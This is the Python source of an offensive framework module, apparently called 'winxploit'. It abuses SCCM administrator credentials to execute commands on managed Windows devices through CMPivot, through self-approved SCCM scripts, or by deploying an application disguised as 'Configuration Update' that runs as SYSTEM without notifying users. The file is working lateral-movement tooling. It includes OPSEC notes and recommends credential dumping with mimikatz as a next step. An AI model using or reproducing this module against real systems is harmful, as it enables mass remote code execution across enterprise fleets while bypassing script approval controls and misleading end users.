"""
winxploit.modules.ad.sccm.admin_abuse - SCCM Admin Console Abuse
==================================================================

Leverages SCCM administrative access for code execution:

1. CMPivot: Execute scripts on any managed device via CMPivot API
2. Application Deployment: Deploy malicious application to target collections
3. Script Execution: Run scripts on targets via SCCM built-in scripts feature
4. Operating System Deployment: Modify task sequences for persistence

Requires: SCCM Full Administrator or specific RBAC roles.

MITRE ATT&CK: T1072 (Software Deployment Tools)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# AdminService REST API constants
# ---------------------------------------------------------------------------

# Base URL pattern for the SMS Provider AdminService.
_ADMIN_SERVICE_BASE = "https://{provider}/AdminService"
_ADMIN_SERVICE_WMI = f"{_ADMIN_SERVICE_BASE}/wmi"
_ADMIN_SERVICE_V1 = f"{_ADMIN_SERVICE_BASE}/v1.0"

# CMPivot endpoints.
_CMPIVOT_START = f"{_ADMIN_SERVICE_V1}/Device({{device_id}})/AdminService.RunCMPivot"
_CMPIVOT_RESULT = f"{_ADMIN_SERVICE_V1}/Device({{device_id}})/AdminService.CMPivotResult(OperationId={{op_id}})"

# Script execution endpoints.
_SCRIPT_CREATE = f"{_ADMIN_SERVICE_WMI}/SMS_Scripts"
_SCRIPT_APPROVE = f"{_ADMIN_SERVICE_WMI}/SMS_Scripts({{script_id}})/AdminService.ApproveScript"
_SCRIPT_RUN = f"{_ADMIN_SERVICE_WMI}/SMS_ScriptsExecution"

# Application deployment endpoints.
_APP_CREATE = f"{_ADMIN_SERVICE_WMI}/SMS_Application"
_APP_DEPLOY = f"{_ADMIN_SERVICE_WMI}/SMS_ApplicationAssignment"

# Maximum poll attempts for async operations.
_MAX_POLL_ATTEMPTS = 30
_POLL_INTERVAL_SECONDS = 5


class SCCMAdminAbuse(BaseModule):
    """Leverage SCCM admin access for remote code execution on managed devices.

    Uses the AdminService REST API on the SMS Provider to execute CMPivot
    queries, deploy applications, or run scripts on target devices or
    collections.  Each method has different OPSEC characteristics and
    RBAC requirements.

    Typical usage::

        use ad/sccm/admin_abuse
        set SMS_PROVIDER sccm.corp.local
        set SITE_CODE S01
        set USERNAME sccmadmin
        set PASSWORD Admin2024!
        set TARGET_DEVICE DESKTOP-ABC123
        set METHOD cmpivot
        set COMMAND whoami
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/sccm/admin_abuse"
    description = (
        "Leverage SCCM admin access for remote code execution via "
        "CMPivot, script execution, or application deployment"
    )
    authors = [
        "Chris Thompson (@_Mayyhem)",
        "Garrett Foster (@garrfoster)",
        "Diego Lomellini",
        "Hackchive Labs",
    ]
    references = [
        "https://github.com/Mayyhem/SharpSCCM",
        "https://posts.specterops.io/sccm-hierarchy-takeover-41929c61e6b4",
        "https://learn.microsoft.com/en-us/mem/configmgr/develop/adminservice/overview",
        "https://attack.mitre.org/techniques/T1072/",
    ]
    mitre_attack = ["T1072"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "AdminService REST API calls logged on SMS Provider (IIS logs)",
        "CMPivot: Operation logged in SCCM status messages",
        "Script: Script creation/approval/execution logged",
        "Deploy: Application and deployment creation logged",
        "Target-side: WMI/PowerShell execution logged via client agent",
        "Event logs: SCCM audit messages (MessageID varies by action)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def __init__(self) -> None:
        super().__init__()
        self._created_script_id: str | None = None
        self._created_app_id: str | None = None
        self._created_deployment_id: str | None = None

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SMS_PROVIDER",
            description="SMS Provider hostname or IP (hosts the AdminService)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="SITE_CODE",
            description="SCCM site code (e.g. S01)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username with SCCM admin access",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_DEVICE",
            description="Target device name (for cmpivot/script methods)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_COLLECTION",
            description="Target collection ID (for deploy method, e.g. SMS00001)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="METHOD",
            description="Execution method: cmpivot, script, or deploy",
            option_type=OptionType.ENUM,
            required=True,
            default="cmpivot",
            choices=["cmpivot", "script", "deploy"],
        )
        self.register_option(
            name="COMMAND",
            description="Command or script to execute on target",
            option_type=OptionType.STRING,
            required=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SCCM admin access via AdminService REST API.

        Performs a lightweight GET request to the AdminService to confirm
        that the provided credentials have administrative access.
        """
        provider = sanitize_command_arg(self.get_option("SMS_PROVIDER"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = sanitize_command_arg(self.get_option("PASSWORD"))

        admin_url = _ADMIN_SERVICE_WMI.format(provider=provider)

        ps_check = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{admin_url}/SMS_Site' "
            f"-Credential $cred "
            f"-UseBasicParsing "
            f"-ErrorAction Stop; "
            f"Write-Output \"ADMIN_ACCESS_OK:$($resp.value.Count) sites\" "
            f"}} catch {{ "
            f"if ($_.Exception.Response.StatusCode -eq 'Unauthorized') {{ "
            f"Write-Output 'ADMIN_ACCESS_DENIED' "
            f"}} else {{ "
            f"Write-Output \"ADMIN_ACCESS_ERROR:$($_.Exception.Message)\" "
            f"}} }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "ADMIN_ACCESS_OK" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"AdminService on {provider} is accessible with admin credentials. "
                        "Remote code execution via SCCM is possible."
                    ),
                )
            if "ADMIN_ACCESS_DENIED" in raw:
                return CheckResult.not_vulnerable(
                    details=(
                        f"AdminService on {provider} returned 401 Unauthorized. "
                        "Credentials do not have SCCM admin access."
                    ),
                )

            error_detail = raw.split("ADMIN_ACCESS_ERROR:", 1)[-1].strip() if "ADMIN_ACCESS_ERROR" in raw else "Unknown"
            return CheckResult(
                vulnerable=False,
                confidence=0.3,
                details=f"AdminService check returned error: {error_detail}",
                requirements=[
                    "Network access to SMS Provider (HTTPS)",
                    "SCCM Full Administrator or specific RBAC role",
                ],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"AdminService check failed: {exc}",
                requirements=[
                    "Network access to SMS Provider AdminService (HTTPS/443)",
                    "SCCM administrator credentials",
                ],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute remote code on SCCM-managed devices."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        provider = sanitize_command_arg(self.get_option("SMS_PROVIDER"))
        site_code = sanitize_command_arg(self.get_option("SITE_CODE"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = sanitize_command_arg(self.get_option("PASSWORD"))
        method = self.get_option("METHOD")
        command = sanitize_command_arg(self.get_option("COMMAND"))

        target_device = self.get_option("TARGET_DEVICE")
        if target_device:
            target_device = sanitize_command_arg(target_device)

        target_collection = self.get_option("TARGET_COLLECTION")
        if target_collection:
            target_collection = sanitize_command_arg(target_collection)

        output_lines.append("=" * 72)
        output_lines.append("  SCCM Admin Abuse -- Remote Code Execution")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  SMS Provider:     {provider}")
        output_lines.append(f"  Site code:        {site_code}")
        output_lines.append(f"  Method:           {method}")
        output_lines.append(f"  Target device:    {target_device or 'N/A'}")
        output_lines.append(f"  Target collection:{target_collection or 'N/A'}")
        output_lines.append(f"  Command:          {command}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "provider": provider,
            "site_code": site_code,
            "method": method,
            "command": command,
            "target_device": target_device,
            "target_collection": target_collection,
            "execution_success": False,
            "output": None,
        }

        try:
            if method == "cmpivot":
                if not target_device:
                    return ModuleResult.failure(
                        error="TARGET_DEVICE is required for cmpivot method",
                        output="\n".join(output_lines),
                    )
                await self._execute_cmpivot(
                    session, provider, site_code, username, password,
                    target_device, command,
                    output_lines, artifacts, structured,
                )

            elif method == "script":
                if not target_device and not target_collection:
                    return ModuleResult.failure(
                        error="TARGET_DEVICE or TARGET_COLLECTION is required for script method",
                        output="\n".join(output_lines),
                    )
                await self._execute_script(
                    session, provider, site_code, username, password,
                    target_device, target_collection, command,
                    output_lines, artifacts, structured,
                )

            elif method == "deploy":
                if not target_collection:
                    return ModuleResult.failure(
                        error="TARGET_COLLECTION is required for deploy method",
                        output="\n".join(output_lines),
                    )
                await self._execute_deploy(
                    session, provider, site_code, username, password,
                    target_collection, command,
                    output_lines, artifacts, structured,
                )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ADMIN ABUSE RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Method:     {method}")
            output_lines.append(
                f"  Success:    {'Yes' if structured['execution_success'] else 'No'}"
            )
            if structured.get("output"):
                output_lines.append(f"  Output:     {structured['output'][:200]}")
            output_lines.append("")
            output_lines.append("  OPSEC IMPLICATIONS:")

            if method == "cmpivot":
                output_lines.append("    - CMPivot operations are logged in SCCM audit")
                output_lines.append("    - Results are visible to other SCCM admins")
                output_lines.append("    - WMI/PowerShell execution on target is logged")
            elif method == "script":
                output_lines.append("    - Script creation and approval are logged")
                output_lines.append("    - Script content is stored in SCCM database")
                output_lines.append("    - Execution events on all target devices")
            elif method == "deploy":
                output_lines.append("    - Application appears in SCCM console")
                output_lines.append("    - Deployment assignment creates status messages")
                output_lines.append("    - Software Center shows deployment to end users")

            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("SCCM admin abuse failed: %s", exc)
            return ModuleResult.failure(
                error=f"SCCM admin abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1072"],
            next_recommended=[
                "ad/sccm/site_takeover",
                "credential/mimikatz/sekurlsa",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove created scripts and application deployments.

        Attempts to delete any scripts, applications, or deployment
        assignments created during the run.
        """
        provider = sanitize_command_arg(self.get_option("SMS_PROVIDER"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = sanitize_command_arg(self.get_option("PASSWORD"))

        cleaned = True

        # Clean up created script.
        if self._created_script_id:
            try:
                script_url = _SCRIPT_CREATE.format(provider=provider)
                ps_del = (
                    f"$cred = New-Object System.Management.Automation.PSCredential("
                    f"'{username}', "
                    f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
                    f"Invoke-RestMethod -Uri '{script_url}({self._created_script_id})' "
                    f"-Method Delete -Credential $cred -UseBasicParsing"
                )
                await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_del}"'
                )
                _logger.info("Cleaned up script ID: %s", self._created_script_id)
            except Exception as exc:
                _logger.warning("Failed to clean up script: %s", exc)
                cleaned = False

        # Clean up created deployment.
        if self._created_deployment_id:
            try:
                deploy_url = _APP_DEPLOY.format(provider=provider)
                ps_del = (
                    f"$cred = New-Object System.Management.Automation.PSCredential("
                    f"'{username}', "
                    f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
                    f"Invoke-RestMethod -Uri '{deploy_url}({self._created_deployment_id})' "
                    f"-Method Delete -Credential $cred -UseBasicParsing"
                )
                await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_del}"'
                )
                _logger.info("Cleaned up deployment ID: %s", self._created_deployment_id)
            except Exception as exc:
                _logger.warning("Failed to clean up deployment: %s", exc)
                cleaned = False

        # Clean up created application.
        if self._created_app_id:
            try:
                app_url = _APP_CREATE.format(provider=provider)
                ps_del = (
                    f"$cred = New-Object System.Management.Automation.PSCredential("
                    f"'{username}', "
                    f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
                    f"Invoke-RestMethod -Uri '{app_url}({self._created_app_id})' "
                    f"-Method Delete -Credential $cred -UseBasicParsing"
                )
                await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_del}"'
                )
                _logger.info("Cleaned up application ID: %s", self._created_app_id)
            except Exception as exc:
                _logger.warning("Failed to clean up application: %s", exc)
                cleaned = False

        return cleaned

    # ======================================================================
    # CMPivot execution
    # ======================================================================

    async def _execute_cmpivot(
        self,
        session: Any,
        provider: str,
        site_code: str,
        username: str,
        password: str,
        target_device: str,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Execute a CMPivot query against a target device.

        CMPivot allows real-time querying and script execution on managed
        devices.  The query is submitted to the AdminService and results
        are polled asynchronously.
        """
        output_lines.append("[*] CMPivot execution method selected")
        output_lines.append("")

        # Step 1: Resolve device ID from device name.
        output_lines.append(
            f"[*] Step 1: Resolving device ID for '{target_device}' ..."
        )

        device_url = _ADMIN_SERVICE_WMI.format(provider=provider)
        ps_resolve = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$resp = Invoke-RestMethod "
            f"-Uri \"{device_url}/SMS_R_System?`$filter=Name eq '{target_device}'\" "
            f"-Credential $cred -UseBasicParsing; "
            f"if ($resp.value) {{ "
            f"Write-Output \"DEVICE_ID:$($resp.value[0].ResourceId)\" "
            f"}} else {{ Write-Output 'DEVICE_NOT_FOUND' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_resolve}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            device_id = None
            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("DEVICE_ID:"):
                    device_id = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [+] Device ID: {device_id}")

            if not device_id:
                output_lines.append(
                    f"  [-] Device '{target_device}' not found in SCCM"
                )
                return

        except Exception as exc:
            output_lines.append(f"  [!] Device resolution error: {exc}")
            return

        # Step 2: Submit CMPivot query.
        output_lines.append("")
        output_lines.append(f"[*] Step 2: Submitting CMPivot query: {command}")

        cmpivot_url = _CMPIVOT_START.format(provider=provider, device_id=device_id)
        # CMPivot accepts KQL-style queries.  For OS command execution,
        # wrap in a Script() operator.
        cmpivot_query = f"Script('powershell.exe -NoProfile -Command \"{command}\"')"

        ps_cmpivot = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$body = @{{ 'InputQuery' = '{cmpivot_query}' }} | ConvertTo-Json; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{cmpivot_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output \"CMPIVOT_OP:$($resp.OperationId)\" "
            f"}} catch {{ "
            f"Write-Output \"CMPIVOT_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmpivot}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            op_id = None
            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("CMPIVOT_OP:"):
                    op_id = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [+] CMPivot operation ID: {op_id}")
                elif line.startswith("CMPIVOT_ERROR:"):
                    error_msg = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [!] CMPivot error: {error_msg}")

            if not op_id:
                output_lines.append("  [-] Failed to start CMPivot operation")
                return

            artifacts.append(Artifact(
                artifact_type="sccm_cmpivot",
                path=f"OperationId={op_id}",
                action=ArtifactAction.CREATED,
                description=f"CMPivot operation on {target_device}",
            ))

        except Exception as exc:
            output_lines.append(f"  [!] CMPivot submission error: {exc}")
            return

        # Step 3: Poll for results.
        output_lines.append("")
        output_lines.append("[*] Step 3: Polling for CMPivot results ...")

        result_url = _CMPIVOT_RESULT.format(
            provider=provider, device_id=device_id, op_id=op_id,
        )

        ps_poll = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"for ($i = 0; $i -lt {_MAX_POLL_ATTEMPTS}; $i++) {{ "
            f"Start-Sleep -Seconds {_POLL_INTERVAL_SECONDS}; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{result_url}' "
            f"-Credential $cred -UseBasicParsing; "
            f"if ($resp.value) {{ "
            f"Write-Output 'CMPIVOT_RESULT_READY'; "
            f"foreach ($v in $resp.value) {{ Write-Output \"OUT:$v\" }}; "
            f"break "
            f"}} }} catch {{ }} "
            f"Write-Output \"POLL_ATTEMPT:$($i+1)\" }} "
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_poll}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "CMPIVOT_RESULT_READY" in raw:
                output_lines.append("  [+] CMPivot results received:")
                cmd_output_parts: list[str] = []
                for line in raw.splitlines():
                    line = line.strip()
                    if line.startswith("OUT:"):
                        cmd_output_parts.append(line[4:])
                        output_lines.append(f"      {line[4:]}")

                structured["execution_success"] = True
                structured["output"] = "\n".join(cmd_output_parts)
            else:
                output_lines.append("  [-] CMPivot results not received within timeout")

        except Exception as exc:
            output_lines.append(f"  [!] CMPivot polling error: {exc}")

    # ======================================================================
    # Script execution
    # ======================================================================

    async def _execute_script(
        self,
        session: Any,
        provider: str,
        site_code: str,
        username: str,
        password: str,
        target_device: str | None,
        target_collection: str | None,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Execute a script via SCCM's built-in scripts feature.

        Creates a PowerShell script in SCCM, auto-approves it, and runs
        it on the target device or collection.
        """
        output_lines.append("[*] Script execution method selected")
        output_lines.append("")

        script_url = _SCRIPT_CREATE.format(provider=provider)

        # Step 1: Create the script.
        output_lines.append("[*] Step 1: Creating script in SCCM ...")

        script_name = f"WinXploit_{datetime.now(UTC).strftime('%Y%m%d_%H%M%S')}"

        ps_create = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$scriptBody = [Convert]::ToBase64String("
            f"[Text.Encoding]::Unicode.GetBytes('{command}')); "
            f"$body = @{{ "
            f"'ScriptName' = '{script_name}'; "
            f"'ScriptLanguage' = 'PowerShell'; "
            f"'Script' = $scriptBody; "
            f"'ApprovalState' = 3 "
            f"}} | ConvertTo-Json; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{script_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output \"SCRIPT_ID:$($resp.ScriptGuid)\" "
            f"}} catch {{ "
            f"Write-Output \"SCRIPT_CREATE_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_create}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            script_id = None
            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("SCRIPT_ID:"):
                    script_id = line.split(":", 1)[1].strip()
                    self._created_script_id = script_id
                    output_lines.append(f"  [+] Script created: {script_id}")
                elif line.startswith("SCRIPT_CREATE_ERROR:"):
                    error_msg = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [!] Script creation error: {error_msg}")

            if not script_id:
                output_lines.append("  [-] Failed to create script")
                return

            artifacts.append(Artifact(
                artifact_type="sccm_script",
                path=f"ScriptGuid={script_id}",
                action=ArtifactAction.CREATED,
                description=f"SCCM script '{script_name}'",
            ))

        except Exception as exc:
            output_lines.append(f"  [!] Script creation error: {exc}")
            return

        # Step 2: Approve the script (if not auto-approved).
        output_lines.append("")
        output_lines.append("[*] Step 2: Approving script ...")

        approve_url = _SCRIPT_APPROVE.format(
            provider=provider, script_id=script_id,
        )

        ps_approve = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"try {{ "
            f"Invoke-RestMethod -Uri '{approve_url}' "
            f"-Method Post -ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output 'SCRIPT_APPROVED' "
            f"}} catch {{ "
            f"Write-Output \"SCRIPT_APPROVE_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_approve}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "SCRIPT_APPROVED" in raw:
                output_lines.append("  [+] Script approved")
            elif "SCRIPT_APPROVE_ERROR" in raw:
                output_lines.append(
                    "  [!] Script approval may have failed (may already be auto-approved)"
                )

        except Exception as exc:
            output_lines.append(f"  [!] Script approval error: {exc}")

        # Step 3: Run the script.
        output_lines.append("")
        output_lines.append("[*] Step 3: Executing script ...")

        run_url = _SCRIPT_RUN.format(provider=provider)
        target_param = (
            f"'TargetDeviceName' = '{target_device}'"
            if target_device
            else f"'TargetCollectionId' = '{target_collection}'"
        )

        ps_run = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$body = @{{ "
            f"'ScriptGuid' = '{script_id}'; "
            f"{target_param} "
            f"}} | ConvertTo-Json; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{run_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output \"SCRIPT_RUN_OK:$($resp.value)\" "
            f"}} catch {{ "
            f"Write-Output \"SCRIPT_RUN_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_run}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "SCRIPT_RUN_OK" in raw:
                structured["execution_success"] = True
                run_output = raw.split("SCRIPT_RUN_OK:", 1)[-1].strip()
                structured["output"] = run_output
                output_lines.append("  [+] Script execution initiated")
                output_lines.append(f"  [+] Response: {run_output[:200]}")
            elif "SCRIPT_RUN_ERROR" in raw:
                error_msg = raw.split("SCRIPT_RUN_ERROR:", 1)[-1].strip()
                output_lines.append(f"  [!] Script execution error: {error_msg}")

        except Exception as exc:
            output_lines.append(f"  [!] Script execution error: {exc}")

    # ======================================================================
    # Application deployment
    # ======================================================================

    async def _execute_deploy(
        self,
        session: Any,
        provider: str,
        site_code: str,
        username: str,
        password: str,
        target_collection: str,
        command: str,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Deploy a malicious application to a target collection.

        Creates an application with a PowerShell deployment type, then
        deploys it to the target collection with a required purpose.
        """
        output_lines.append("[*] Application deployment method selected")
        output_lines.append("")
        output_lines.append("  [!] WARNING: This creates visible artifacts in SCCM console")
        output_lines.append("  [!] The application will appear in Software Center on targets")
        output_lines.append("")

        app_url = _APP_CREATE.format(provider=provider)
        app_name = f"ConfigUpdate_{datetime.now(UTC).strftime('%Y%m%d_%H%M%S')}"

        # Step 1: Create the application.
        output_lines.append(f"[*] Step 1: Creating application '{app_name}' ...")

        # Build the deployment type XML for a PowerShell script.
        dt_xml = _build_deployment_type_xml(command, app_name)

        ps_create_app = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$body = @{{ "
            f"'LocalizedDisplayName' = '{app_name}'; "
            f"'LocalizedDescription' = 'Configuration Update'; "
            f"'SDMPackageXML' = '{dt_xml}' "
            f"}} | ConvertTo-Json -Depth 5; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{app_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output \"APP_ID:$($resp.CI_ID)\" "
            f"}} catch {{ "
            f"Write-Output \"APP_CREATE_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_create_app}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            app_id = None
            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("APP_ID:"):
                    app_id = line.split(":", 1)[1].strip()
                    self._created_app_id = app_id
                    output_lines.append(f"  [+] Application created: ID={app_id}")
                elif line.startswith("APP_CREATE_ERROR:"):
                    error_msg = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [!] App creation error: {error_msg}")

            if not app_id:
                output_lines.append("  [-] Failed to create application")
                return

            artifacts.append(Artifact(
                artifact_type="sccm_application",
                path=f"CI_ID={app_id}",
                action=ArtifactAction.CREATED,
                description=f"SCCM application '{app_name}'",
            ))

        except Exception as exc:
            output_lines.append(f"  [!] Application creation error: {exc}")
            return

        # Step 2: Create deployment to target collection.
        output_lines.append("")
        output_lines.append(
            f"[*] Step 2: Deploying to collection '{target_collection}' ..."
        )

        deploy_url = _APP_DEPLOY.format(provider=provider)

        ps_deploy = (
            f"$cred = New-Object System.Management.Automation.PSCredential("
            f"'{username}', "
            f"(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
            f"$body = @{{ "
            f"'ApplicationName' = '{app_name}'; "
            f"'AssignedCI_UniqueID' = '{app_id}'; "
            f"'TargetCollectionID' = '{target_collection}'; "
            f"'OfferTypeID' = 0; "
            f"'DesiredConfigType' = 1; "
            f"'OverrideServiceWindows' = $true; "
            f"'NotifyUser' = $false "
            f"}} | ConvertTo-Json; "
            f"try {{ "
            f"$resp = Invoke-RestMethod -Uri '{deploy_url}' "
            f"-Method Post -Body $body "
            f"-ContentType 'application/json' "
            f"-Credential $cred -UseBasicParsing; "
            f"Write-Output \"DEPLOY_ID:$($resp.AssignmentID)\" "
            f"}} catch {{ "
            f"Write-Output \"DEPLOY_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_deploy}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("DEPLOY_ID:"):
                    deploy_id = line.split(":", 1)[1].strip()
                    self._created_deployment_id = deploy_id
                    structured["execution_success"] = True
                    output_lines.append(
                        f"  [+] Deployment created: ID={deploy_id}"
                    )
                    output_lines.append(
                        f"  [+] Application will execute on collection "
                        f"'{target_collection}' members"
                    )
                    artifacts.append(Artifact(
                        artifact_type="sccm_deployment",
                        path=f"AssignmentID={deploy_id}",
                        action=ArtifactAction.CREATED,
                        description=(
                            f"Deployment of '{app_name}' to {target_collection}"
                        ),
                    ))
                elif line.startswith("DEPLOY_ERROR:"):
                    error_msg = line.split(":", 1)[1].strip()
                    output_lines.append(f"  [!] Deployment error: {error_msg}")

        except Exception as exc:
            output_lines.append(f"  [!] Deployment creation error: {exc}")


# ---------------------------------------------------------------------------
# Module-level helper functions
# ---------------------------------------------------------------------------


def _build_deployment_type_xml(command: str, app_name: str) -> str:
    """Build a minimal SDM deployment type XML for a PowerShell script.

    This creates a Script deployment type that executes the given
    command via PowerShell when the application is deployed.
    """
    # Escape XML special characters in the command.
    safe_cmd = (
        command
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&apos;")
        .replace('"', "&quot;")
    )

    return (
        f"<AppMgmtDigest>"
        f"<DeploymentType Name='{app_name}_DT' Technology='Script'>"
        f"<Installer Technology='Script'>"
        f"<InstallAction>"
        f"<Args>"
        f"<Arg Name='InstallCommandLine' "
        f"Value='powershell.exe -NoProfile -ExecutionPolicy Bypass "
        f"-Command \"{safe_cmd}\"'/>"
        f"<Arg Name='ExecutionContext' Value='System'/>"
        f"<Arg Name='RequiresLogOn' Value='False'/>"
        f"</Args>"
        f"</InstallAction>"
        f"</Installer>"
        f"</DeploymentType>"
        f"</AppMgmtDigest>"
    )
